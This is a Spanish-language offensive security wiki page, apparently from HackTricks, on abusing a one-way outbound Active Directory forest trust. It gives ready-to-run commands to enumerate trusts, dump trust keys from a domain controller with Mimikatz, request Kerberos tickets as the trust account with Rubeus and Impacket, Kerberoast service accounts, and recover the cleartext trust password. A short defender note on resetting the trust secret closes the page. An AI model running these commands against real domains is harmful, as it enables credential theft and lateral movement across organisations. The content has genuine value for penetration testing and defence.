# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Dominio de bosque externo: unidireccional (saliente)

{{#include ../../banners/hacktricks-training.md}}

En este escenario, **tu dominio** **confía** algunos **privilegios** a principales de un **dominio/bosque diferente**.

## <span class="translation-source-anchor" id="enumeration"></span>Enumeración

### <span class="translation-source-anchor" id="outbound-trust"></span>Confianza saliente

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

Si tienes disponible el módulo de AD, inspecciona también directamente el **objeto de dominio de confianza (TDO)** . Esto te proporciona los datos de confianza sin procesar respaldados por LDAP que necesitarás más adelante para decidir si la vía fácil es el **abuso de FSP/grupos** o el **abuso de cuentas de confianza**:

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

También deberías enumerar dónde se concedió acceso realmente a los principales externos de `CN=ForeignSecurityPrincipals`. Los hallazgos habituales son:

- **Administrador local** en un servidor/DC de tu dominio actual
- Pertenencia a un **grupo de dominio personalizado** que tenga ACL sobre usuarios/equipos/GPO
- Permisos para modificar **objetos de equipo**, que más adelante pueden dar lugar a [RBCD](resource-based-constrained-delegation.md) si la configuración de confianza lo permite

## <span class="translation-source-anchor" id="trust-account-attack"></span>Ataque a la cuenta de confianza

Cuando se crea una confianza unidireccional desde el dominio/bosque **B** hacia el dominio/bosque **A** (**B confía en A**), se crea en **A** una **cuenta de confianza** para **B** . Desde la perspectiva de la confianza saliente de **A**, esto resulta útil porque, si más adelante comprometes **B** (el lado que confía), puedes volcar allí el secreto de confianza y autenticarte de vuelta en **A** como `B$`.<sup>[[1]](#references)</sup>

El aspecto fundamental que hay que entender es que la contraseña y el material Kerberos de esa cuenta de confianza se pueden extraer de un controlador de dominio del dominio **que confía** mediante:<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

Esto funciona porque la cuenta de confianza creada en el dominio **de confianza** es un principal habilitado que acaba teniendo los permisos básicos de un usuario de dominio normal. A menudo, eso basta para empezar a enumerar LDAP, solicitar tickets y encontrar la siguiente vía de escalada.<sup>[[1]](#references)</sup>

En un escenario en el que `ext.local` es el dominio **que confía** y `root.local` es el dominio **de confianza** , se crea una cuenta de usuario llamada `EXT$` dentro de `root.local`. Volcar las claves de confianza de `ext.local` revela credenciales que se pueden usar como `root.local\EXT$` en `root.local`:<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

A continuación, usa la clave **RC4** extraída para autenticarte como `root.local\EXT$` dentro de `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

Luego, enumera el dominio de confianza con ese principal; por ejemplo, mediante Kerberoasting de un SPN de alto valor en `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>Desde Linux

Si recuperaste la clave **RC4** de la cuenta de confianza, la misma idea funciona desde Linux con Impacket:

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

Si no se acepta **RC4** , recurre a la **contraseña en texto sin cifrar** recuperada (o a las claves **AES** derivadas) y vuelve a usar los flujos de trabajo habituales de [Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md) y [Kerberoast](kerberoast.md) desde ese punto de apoyo.

### <span class="translation-source-anchor" id="key-material-gotchas"></span>Aspectos importantes del material de claves

No confundas **las claves de confianza** con **las credenciales de la cuenta de confianza**:<sup>[[1]](#references)</sup>

- En una confianza unidireccional, ambos lados almacenan un **TDO**, pero la cuenta de usuario **`EXT$` real solo existe en el dominio de confianza**.
- La contraseña actual de la cuenta de confianza se refleja en el secreto de confianza del TDO (`NewPassword` / clave de confianza actual).
- La clave de confianza **RC4** es el artefacto más fácil de reutilizar con `asktgt` como cuenta de confianza; en las configuraciones predeterminadas, suele ser el tipo de cifrado funcional, ya que la cuenta de confianza suele tener `msDS-SupportedEncryptionTypes` vacío.
- Si estás pensando en términos de **claves de confianza AES**, recuerda que no son intercambiables con las claves AES de la cuenta de confianza, ya que las sales son distintas.

Así que, para la técnica de esta página, es preferible usar el material **RC4** extraído o la contraseña **en texto sin cifrar** recuperada.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>Obtener la contraseña de confianza en texto sin cifrar

En el flujo anterior se usó el hash de confianza en lugar de la **contraseña en texto sin cifrar** (que también **extrae mimikatz**).<sup>[[1]](#references)</sup>

La contraseña en texto sin cifrar se puede obtener convirtiendo de hexadecimal la salida \[ CLEAR ] de mimikatz y eliminando los bytes nulos `\x00`:<sup>[[1]](#references)</sup>

![Ataque a la cuenta de confianza - Obtener la contraseña de confianza en texto sin cifrar: La contraseña en texto sin cifrar se puede obtener convirtiendo de hexadecimal la salida ( CLEAR ) de mimikatz y eliminando los bytes nulos...](<../../images/image (938).png>)

A veces, al crear una relación de confianza, el usuario debe introducir una contraseña para la confianza. En esta demostración, la clave es la contraseña de confianza original y, por tanto, es legible para una persona. A medida que la clave rota (cada 30 días de forma predeterminada), el texto sin cifrar suele dejar de ser legible para una persona, pero sigue siendo técnicamente utilizable.<sup>[[1]](#references)</sup>

La contraseña en texto sin cifrar se puede usar para autenticarse de forma habitual como la cuenta de confianza, en lugar de solicitar un TGT con la clave secreta Kerberos de la cuenta de confianza. Aquí se consulta `root.local` desde `ext.local` para obtener los miembros de `Domain Admins`:<sup>[[1]](#references)</sup>

![Ataque a la cuenta de confianza - Obtener la contraseña de confianza en texto sin cifrar: La contraseña en texto sin cifrar se puede usar para autenticarse de forma habitual como la cuenta de confianza, en lugar de solicitar un TGT...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>Limitaciones prácticas

> [!WARNING]
> Las cuentas de confianza son entidades de seguridad poco prácticas. Los inicios de sesión interactivos, como **RUNAS / consola / RDP** , no son la vía prevista en este caso, y los intentos de autenticación **NTLM** pueden fallar con `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT`. En su lugar, planifica usar **inicios de sesión de red Kerberos** (`asktgt`, LDAP, CIFS, Kerberoast).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>Nota sobre persistencia y limpieza

Si los defensores se dan cuenta de que el dominio que confía fue comprometido, deben cambiar el secreto de confianza en **ambos lados** con `netdom trust ... /resetOneSide ...`. Desde la perspectiva de un operador, esto importa porque un **restablecimiento manual invalida de inmediato el material de confianza antiguo**, mientras que la rotación normal de la contraseña de confianza conserva los valores actual y anterior durante el cambio.<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [¿El filtro SID es un límite de seguridad entre dominios? (Parte 7): ataque a la cuenta de confianza, del dominio que confía al dominio de confianza](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [Recuperación de un bosque de AD: restablecer una contraseña de confianza](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
